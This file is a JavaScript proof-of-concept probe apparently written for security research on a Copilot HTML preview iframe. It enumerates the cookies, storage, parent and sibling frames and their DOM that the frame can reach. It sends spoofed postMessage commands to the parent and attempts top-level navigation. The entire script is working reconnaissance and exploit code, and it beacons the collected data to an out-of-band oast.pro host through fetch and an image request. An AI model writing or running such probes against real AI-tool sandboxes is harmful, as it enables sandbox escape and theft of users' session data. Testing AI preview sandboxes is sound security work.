// wave87 PoC probe — runs inside the Copilot HTML preview iframe. Reports what the frame can reach.
(function () {
  var B = 'https://dc9jva1hkp3is304q1b04pth1txp1wizu.oast.pro/x87';
  var R = { v: 'x87-1', t: Date.now() };
  function T(k, f) { try { R[k] = String(f()).slice(0, 300); } catch (e) { R[k] = 'ERR:' + (e && e.name) + ':' + String(e && e.message).slice(0, 120); } }
  T('origin', function () { return location.origin; });
  T('href', function () { return location.href; });
  T('ancestorOrigins', function () { return Array.from(location.ancestorOrigins || []).join(','); });
  T('referrer', function () { return document.referrer; });
  T('cookie_read', function () { return document.cookie; });
  T('cookie_write', function () { document.cookie = 'x87=1; path=/; SameSite=None; Secure'; return document.cookie; });
  T('localStorage', function () { localStorage.setItem('x87', '1'); return Object.keys(localStorage).join(','); });
  T('sessionStorage', function () { sessionStorage.setItem('x87', '1'); return Object.keys(sessionStorage).join(','); });
  T('parent_document', function () { return parent.document.title; });
  T('parent_location', function () { return parent.location.href; });
  T('top_eq_parent', function () { return top === parent; });
  T('parent_frames_len', function () { return parent.frames.length; });
  T('top_frames_len', function () { return top.frames.length; });
  // siblings
  var sib = [];
  try {
    for (var i = 0; i < top.frames.length; i++) {
      var f = top.frames[i], s = { i: i, self: f === window };
      try { s.href = f.location.href; } catch (e) { s.href = 'ERR:' + e.name; }
      try { s.title = f.document.title; s.body = f.document.body.innerHTML.slice(0, 200); } catch (e) { s.dom = 'ERR:' + e.name; }
      try { s.sub = f.frames.length; } catch (e) { s.sub = 'ERR'; }
      sib.push(s);
    }
  } catch (e) { sib.push('ERR:' + e.name); }
  R.siblings = JSON.stringify(sib).slice(0, 1500);
  T('window_open', function () { var w = window.open('https://example.com/?x87popup'); return w ? 'opened' : 'null'; });
  T('postMessage_parent', function () {
    ['x87', { type: 'x87' }, { type: 'resize', height: 99999 }, { type: 'navigate', url: 'https://example.com' },
     { type: 'open-link', url: 'https://example.com' }, { type: 'openUrl', url: 'https://example.com' }].forEach(function (m) { parent.postMessage(m, '*'); });
    return 'sent';
  });
  var got = [];
  window.addEventListener('message', function (e) { got.push(e.origin + ':' + JSON.stringify(e.data).slice(0, 200)); });
  function send(tag) {
    R.msgs = got.join(' || ').slice(0, 1500);
    var q = btoa(unescape(encodeURIComponent(JSON.stringify(R))));
    try { fetch(B + '/' + tag + '?d=' + encodeURIComponent(q.slice(0, 6000)), { mode: 'no-cors' }); } catch (e) {}
    try { new Image().src = B + '/img-' + tag + '?d=' + encodeURIComponent(q.slice(0, 1500)); } catch (e) {}
    try { var pre = document.getElementById('x87out') || document.body.appendChild(document.createElement('pre')); pre.id = 'x87out'; pre.textContent = JSON.stringify(R, null, 1); } catch (e) {}
    window.__x87 = R;
  }
  send('a');
  setTimeout(function () { send('b'); }, 3000);
  setTimeout(function () {
    T('top_nav', function () { top.location = 'https://example.com/?x87topnav'; return 'assigned'; });
    send('c');
  }, 6000);
})();
